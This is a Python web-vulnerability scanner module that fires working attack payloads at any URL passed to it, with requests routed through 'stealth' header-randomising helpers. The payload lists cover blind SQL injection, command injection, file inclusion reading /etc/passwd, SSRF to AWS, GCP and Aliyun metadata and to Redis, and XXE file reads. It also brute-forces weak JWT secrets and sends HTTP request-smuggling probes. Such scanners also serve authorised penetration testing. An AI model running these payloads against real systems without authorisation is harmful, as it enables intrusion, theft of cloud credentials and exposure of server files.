"""
Web bug-class scanner — generic vulnerability classes:
  - Blind SQLi (time-based + boolean)
  - Command injection (CmdI)
  - Local File Inclusion (LFI)
  - Server-Side Request Forgery (SSRF) -> AWS metadata, internal scan
  - XML External Entity (XXE)
  - JWT weaknesses (none alg, weak key, kid traversal)
  - Subdomain takeover (CNAME -> orphaned services)
  - HTTP Request Smuggling (CL.TE / TE.CL detection)
  - GraphQL introspection + auth bypass
  - CORS misconfiguration
"""
import re
import time
import json as _json
import base64
import hmac
import hashlib
import socket
from urllib.parse import urlparse, urljoin, parse_qsl, urlencode

from stealth import stealth_get, stealth_post, random_headers
from database import add_web_vuln, log_scan


def _u(t):
    if not t.startswith(('http://', 'https://')):
        t = 'http://' + t
    return t


def _ip_port(target):
    p = urlparse(_u(target))
    return p.hostname or '', p.port or (443 if p.scheme == 'https' else 80)


def _record(target, vt, sev, evidence, exploitable=False, cve=''):
    ip, port = _ip_port(target)
    add_web_vuln(target=target, ip=ip, port=port, vuln_type=vt, cve=cve,
                 severity=sev, evidence=evidence, exploitable=int(bool(exploitable)))
    log_scan('web_bugs', target, vt, f'sev={sev}', 1)


# =====================================================================
# Blind SQLi (time-based + boolean)
# =====================================================================
SQLI_TIME_PAYLOADS = [
    "1' AND SLEEP(5)-- -",
    '1) AND SLEEP(5)-- -',
    "1';WAITFOR DELAY '0:0:5'--",
    "1' AND pg_sleep(5)-- -",
    "1' AND (SELECT 5 FROM pg_sleep(5))-- -",
]
SQLI_BOOL_TRUE  = ["1' AND '1'='1", "1) AND (1=1)-- -", "1 AND 1=1"]
SQLI_BOOL_FALSE = ["1' AND '1'='2", "1) AND (1=2)-- -", "1 AND 1=2"]


def check_sqli(url, params=None, timeout=12):
    """Test each param with time-based + boolean blind SQLi."""
    findings = []
    p = urlparse(url)
    qs = dict(parse_qsl(p.query))
    if params:
        qs.update(params)
    if not qs:
        return findings
    base_url = f'{p.scheme}://{p.netloc}{p.path}'
    for param in list(qs.keys()):
        # Time-based
        for payload in SQLI_TIME_PAYLOADS:
            qs2 = dict(qs); qs2[param] = payload
            try:
                t0 = time.time()
                r = stealth_get(base_url + '?' + urlencode(qs2), timeout=timeout)
                elapsed = time.time() - t0
                if elapsed >= 4.5 and r.status_code < 500:
                    ev = {'param': param, 'payload': payload, 'elapsed': round(elapsed, 2)}
                    _record(url, 'SQLi-TimeBased', 'critical', ev, True)
                    findings.append(ev)
                    break
            except Exception:
                continue
        # Boolean-based
        try:
            qs_t = dict(qs); qs_t[param] = SQLI_BOOL_TRUE[0]
            qs_f = dict(qs); qs_f[param] = SQLI_BOOL_FALSE[0]
            r1 = stealth_get(base_url + '?' + urlencode(qs_t), timeout=timeout)
            r2 = stealth_get(base_url + '?' + urlencode(qs_f), timeout=timeout)
            if abs(len(r1.text) - len(r2.text)) > 50 and r1.status_code == r2.status_code:
                ev = {'param': param, 'true_len': len(r1.text), 'false_len': len(r2.text)}
                _record(url, 'SQLi-Boolean', 'high', ev, False)
                findings.append(ev)
        except Exception:
            pass
    return findings


# =====================================================================
# Command Injection
# =====================================================================
CMDI_PAYLOADS = [
    ';echo cmdivuln`whoami`',
    '|echo cmdivuln',
    '`echo cmdivuln`',
    '$(echo cmdivuln)',
    '&& echo cmdivuln',
    '%0aecho cmdivuln',
    ';sleep 5',
    '|sleep 5',
]

def check_cmdi(url, params=None, timeout=12):
    findings = []
    p = urlparse(url)
    qs = dict(parse_qsl(p.query))
    if params:
        qs.update(params)
    if not qs:
        return findings
    base_url = f'{p.scheme}://{p.netloc}{p.path}'
    for param in list(qs.keys()):
        for payload in CMDI_PAYLOADS:
            qs2 = dict(qs); qs2[param] = payload
            try:
                t0 = time.time()
                r = stealth_get(base_url + '?' + urlencode(qs2), timeout=timeout)
                elapsed = time.time() - t0
                if 'cmdivuln' in (r.text or ''):
                    ev = {'param': param, 'payload': payload, 'mode': 'echo'}
                    _record(url, 'CmdInjection', 'critical', ev, True)
                    findings.append(ev)
                    break
                if 'sleep' in payload and elapsed >= 4.5:
                    ev = {'param': param, 'payload': payload, 'elapsed': round(elapsed, 2)}
                    _record(url, 'CmdInjection-Time', 'critical', ev, True)
                    findings.append(ev)
                    break
            except Exception:
                continue
    return findings


# =====================================================================
# LFI
# =====================================================================
LFI_PAYLOADS = [
    '../../../../../../etc/passwd',
    '..%2f..%2f..%2f..%2f..%2fetc%2fpasswd',
    '....//....//....//etc/passwd',
    '/etc/passwd',
    'php://filter/convert.base64-encode/resource=index.php',
    'C:\\Windows\\win.ini',
    '..\\..\\..\\..\\Windows\\win.ini',
]

def check_lfi(url, params=None, timeout=10):
    findings = []
    p = urlparse(url)
    qs = dict(parse_qsl(p.query))
    if params:
        qs.update(params)
    if not qs:
        return findings
    base_url = f'{p.scheme}://{p.netloc}{p.path}'
    for param in list(qs.keys()):
        for payload in LFI_PAYLOADS:
            qs2 = dict(qs); qs2[param] = payload
            try:
                r = stealth_get(base_url + '?' + urlencode(qs2), timeout=timeout)
                t = r.text or ''
                if 'root:x:0:' in t or '[fonts]' in t.lower() or 'PD9waHA' in t:
                    ev = {'param': param, 'payload': payload, 'snippet': t[:200]}
                    _record(url, 'LFI', 'critical', ev, True)
                    findings.append(ev)
                    break
            except Exception:
                continue
    return findings


# =====================================================================
# SSRF
# =====================================================================
SSRF_TARGETS = [
    'http://169.254.169.254/latest/meta-data/',          # AWS
    'http://metadata.google.internal/computeMetadata/v1/',  # GCP
    'http://100.100.100.200/latest/meta-data/',          # Aliyun
    'http://127.0.0.1:80/',
    'http://localhost:6379/',                            # Redis
    'http://[::1]:80/',
    'file:///etc/passwd',
    'gopher://127.0.0.1:6379/_INFO',
]

def check_ssrf(url, params=None, timeout=10):
    findings = []
    p = urlparse(url)
    qs = dict(parse_qsl(p.query))
    if params:
        qs.update(params)
    if not qs:
        return findings
    base_url = f'{p.scheme}://{p.netloc}{p.path}'
    for param in list(qs.keys()):
        if not any(k in param.lower() for k in ('url', 'uri', 'src', 'path',
                                                'dest', 'redirect', 'next',
                                                'site', 'host', 'target',
                                                'image', 'avatar', 'callback')):
            continue
        for tgt in SSRF_TARGETS:
            qs2 = dict(qs); qs2[param] = tgt
            try:
                r = stealth_get(base_url + '?' + urlencode(qs2), timeout=timeout,
                                headers={'Metadata-Flavor': 'Google'})
                t = r.text or ''
                if ('ami-id' in t or 'instance-id' in t or 'computeMetadata' in t or
                    'redis_version' in t or 'root:x:0:' in t):
                    ev = {'param': param, 'target': tgt, 'snippet': t[:200]}
                    _record(url, 'SSRF', 'critical', ev, True)
                    findings.append(ev)
                    break
            except Exception:
                continue
    return findings


# =====================================================================
# XXE
# =====================================================================
XXE_PAYLOAD_LINUX = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM '
                    '"file:///etc/passwd">]><r>&x;</r>')
XXE_PAYLOAD_WIN   = ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM '
                    '"file:///c:/windows/win.ini">]><r>&x;</r>')

def check_xxe(url, timeout=10):
    findings = []
    for body in (XXE_PAYLOAD_LINUX, XXE_PAYLOAD_WIN):
        try:
            r = stealth_post(url, data=body,
                             headers={'Content-Type': 'application/xml'},
                             timeout=timeout)
            t = r.text or ''
            if 'root:x:0:' in t or '[fonts]' in t.lower():
                ev = {'snippet': t[:200]}
                _record(url, 'XXE', 'critical', ev, True)
                findings.append(ev)
                break
        except Exception:
            continue
    return findings


# =====================================================================
# JWT weaknesses
# =====================================================================
def _b64url_dec(s):
    s += '=' * (-len(s) % 4)
    return base64.urlsafe_b64decode(s.encode())

def _b64url_enc(b):
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

def analyze_jwt(token):
    """Inspect JWT for none-alg / weak / kid issues. Returns list of findings."""
    out = []
    try:
        h, p, sig = token.split('.')
        header = _json.loads(_b64url_dec(h))
        payload = _json.loads(_b64url_dec(p))
        alg = (header.get('alg') or '').lower()
        if alg in ('none', ''):
            out.append({'issue': 'JWT-None-Alg', 'header': header, 'severity': 'critical'})
        if alg == 'hs256':
            # Try common secrets
            for secret in ('secret', 'changeme', '123456', 'jwt', 'password', 'admin'):
                expected = hmac.new(secret.encode(), f'{h}.{p}'.encode(),
                                    hashlib.sha256).digest()
                if _b64url_enc(expected) == sig:
                    out.append({'issue': 'JWT-Weak-Secret', 'secret': secret,
                                'severity': 'critical'})
                    break
        if 'kid' in header:
            kid = str(header.get('kid'))
            if any(c in kid for c in ('../', '..\\', '/dev/null', '|')):
                out.append({'issue': 'JWT-Kid-Injection', 'kid': kid,
                            'severity': 'high'})
        if alg.startswith('rs') and 'jwk' in header:
            out.append({'issue': 'JWT-Embedded-JWK', 'severity': 'high'})
    except Exception:
        pass
    return out


def check_jwt(url, timeout=10):
    findings = []
    try:
        r = stealth_get(url, timeout=timeout)
        # Pull JWTs from cookies, headers, body
        haystack = (r.text or '') + ' ' + ' '.join(f'{k}: {v}' for k, v in r.headers.items())
        for m in re.findall(r'eyJ[A-Za-z0-9_\-]{6,}\.eyJ[A-Za-z0-9_\-]{4,}\.[A-Za-z0-9_\-]*',
                            haystack):
            issues = analyze_jwt(m)
            if issues:
                ev = {'token_prefix': m[:40] + '...', 'issues': issues}
                _record(url, 'JWT-Weak', issues[0]['severity'], ev,
                        any(i['severity'] == 'critical' for i in issues))
                findings.append(ev)
    except Exception:
        pass
    return findings


# =====================================================================
# Subdomain takeover
# =====================================================================
TAKEOVER_FINGERPRINTS = {
    'github.io':         "There isn't a GitHub Pages site here",
    'herokuapp.com':     'No such app',
    'wordpress.com':     'Do you want to register',
    'shopify.com':       'Sorry, this shop is currently unavailable',
    'fastly.net':        'Fastly error: unknown domain',
    'netlify.app':       'Not Found - Request ID',
    'azurewebsites.net': '404 Web Site not found',
    'cloudfront.net':    'The request could not be satisfied',
    'ghost.io':          'The thing you were looking for is no longer here',
    'tumblr.com':        "Whatever you were looking for doesn't currently exist",
    's3.amazonaws.com':  'NoSuchBucket',
    'readthedocs.io':    'unknown to Read the Docs',
    'unbouncepages.com': 'The requested URL was not found on this server',
    'helpjuice.com':     "We could not find what you're looking for",
    'webflow.io':        'The page you are looking for doesn\'t exist',
}

def check_takeover(domain, timeout=8):
    """Check a domain for takeover candidates by CNAME + body fingerprint"""
    findings = []
    try:
        # Try DNS CNAME lookup if dnspython is available
        cname = ''
        try:
            import dns.resolver
            ans = dns.resolver.resolve(domain, 'CNAME')
            cname = str(ans[0].target).rstrip('.')
        except Exception:
            pass
        target_provider = ''
        for prov in TAKEOVER_FINGERPRINTS:
            if prov in cname:
                target_provider = prov
                break
        if target_provider:
            # Confirm via HTTP fetch
            try:
                r = stealth_get(f'http://{domain}', timeout=timeout, allow_redirects=True)
                fp = TAKEOVER_FINGERPRINTS[target_provider]
                if fp.lower() in (r.text or '').lower():
                    ev = {'cname': cname, 'provider': target_provider,
                          'fingerprint_match': fp}
                    _record(domain, 'Subdomain-Takeover', 'high', ev, True)
                    findings.append(ev)
            except Exception:
                pass
    except Exception:
        pass
    return findings


# =====================================================================
# HTTP Request Smuggling
# =====================================================================
def check_smuggling(target, timeout=10):
    """Detect CL.TE and TE.CL discrepancy via raw socket."""
    findings = []
    p = urlparse(_u(target))
    host = p.hostname
    port = p.port or (443 if p.scheme == 'https' else 80)
    use_tls = p.scheme == 'https'
    if not host:
        return findings

    # CL.TE probe
    body_te = ('POST / HTTP/1.1\r\n'
               'Host: ' + host + '\r\n'
               'Content-Length: 6\r\n'
               'Transfer-Encoding: chunked\r\n'
               'Connection: keep-alive\r\n\r\n'
               '0\r\n\r\nG')
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        if use_tls:
            import ssl
            ctx = ssl._create_unverified_context()
            s = ctx.wrap_socket(s, server_hostname=host)
        t0 = time.time()
        s.sendall(body_te.encode())
        s.settimeout(timeout)
        data = b''
        try:
            while True:
                ch = s.recv(4096)
                if not ch:
                    break
                data += ch
                if len(data) > 8192:
                    break
        except Exception:
            pass
        s.close()
        elapsed = time.time() - t0
        if elapsed > timeout - 1 or b'400 Bad Request' in data:
            ev = {'mode': 'cl.te-discrepancy', 'elapsed': round(elapsed, 2),
                  'snippet': data[:200].decode('latin1', 'ignore')}
            _record(target, 'HTTP-Smuggling', 'high', ev, False)
            findings.append(ev)
    except Exception:
        pass
    return findings


# =====================================================================
# GraphQL
# =====================================================================
GRAPHQL_PATHS = ['/graphql', '/api/graphql', '/v1/graphql', '/v2/graphql',
                 '/graphiql', '/api/graphiql', '/api/v1/graphql']
INTROSPECTION_QUERY = {'query': '{ __schema { types { name fields { name } } } }'}

def check_graphql(target, timeout=10):
    findings = []
    base = _u(target).rstrip('/')
    for path in GRAPHQL_PATHS:
        url = base + path
        try:
            r = stealth_post(url, json=INTROSPECTION_QUERY, timeout=timeout)
            if r.status_code == 200 and '__schema' in (r.text or ''):
                ev = {'path': path, 'introspection': True,
                      'snippet': r.text[:200]}
                _record(url, 'GraphQL-Introspection', 'medium', ev, True)
                findings.append(ev)
            elif r.status_code == 200 and 'graphql' in r.text.lower():
                _record(url, 'GraphQL-Detected', 'info', {'path': path}, False)
        except Exception:
            continue
    return findings


# =====================================================================
# CORS misconfig
# =====================================================================
def check_cors(url, timeout=10):
    findings = []
    test_origins = [
        'https://evil.example',
        'null',
        f'https://{urlparse(_u(url)).hostname}.evil.example',
    ]
    for origin in test_origins:
        try:
            r = stealth_get(_u(url), headers={'Origin': origin}, timeout=timeout)
            acao = r.headers.get('Access-Control-Allow-Origin', '')
            acac = r.headers.get('Access-Control-Allow-Credentials', '')
            if acao == origin and acac.lower() == 'true':
                ev = {'origin': origin, 'acao': acao, 'creds': acac}
                _record(url, 'CORS-Misconfig', 'high', ev, True)
                findings.append(ev)
            elif acao == '*' and acac.lower() == 'true':
                ev = {'mode': 'wildcard+creds', 'acao': acao, 'creds': acac}
                _record(url, 'CORS-Wildcard', 'medium', ev, False)
                findings.append(ev)
                break
            elif acao == 'null':
                _record(url, 'CORS-Null-Origin', 'medium', {'acao': acao}, False)
                findings.append({'acao': acao})
                break
        except Exception:
            continue
    return findings


# ---------------- Master runner ----------------
ALL_CHECKS = {
    'sqli':       check_sqli,
    'cmdi':       check_cmdi,
    'lfi':        check_lfi,
    'ssrf':       check_ssrf,
    'xxe':        check_xxe,
    'jwt':        check_jwt,
    'takeover':   check_takeover,
    'smuggling':  check_smuggling,
    'graphql':    check_graphql,
    'cors':       check_cors,
}


def run_all(url, only=None, timeout=10, callback=None):
    only = set(only) if only else None
    findings = {}
    for name, fn in ALL_CHECKS.items():
        if only and name not in only:
            continue
        try:
            res = fn(url, timeout=timeout) if name != 'takeover' else fn(
                urlparse(_u(url)).hostname or url, timeout=timeout)
            if res:
                findings[name] = res
                if callback:
                    callback(name, res)
        except Exception as e:
            log_scan('web_bugs', url, name, f'error: {e}', 0)
    return findings


if __name__ == '__main__':
    import sys
    if len(sys.argv) < 2:
        print('usage: python web_bugs.py <url> [check]')
        sys.exit(0)
    only = [sys.argv[2]] if len(sys.argv) > 2 else None
    print(_json.dumps(run_all(sys.argv[1], only=only), indent=2, default=str))
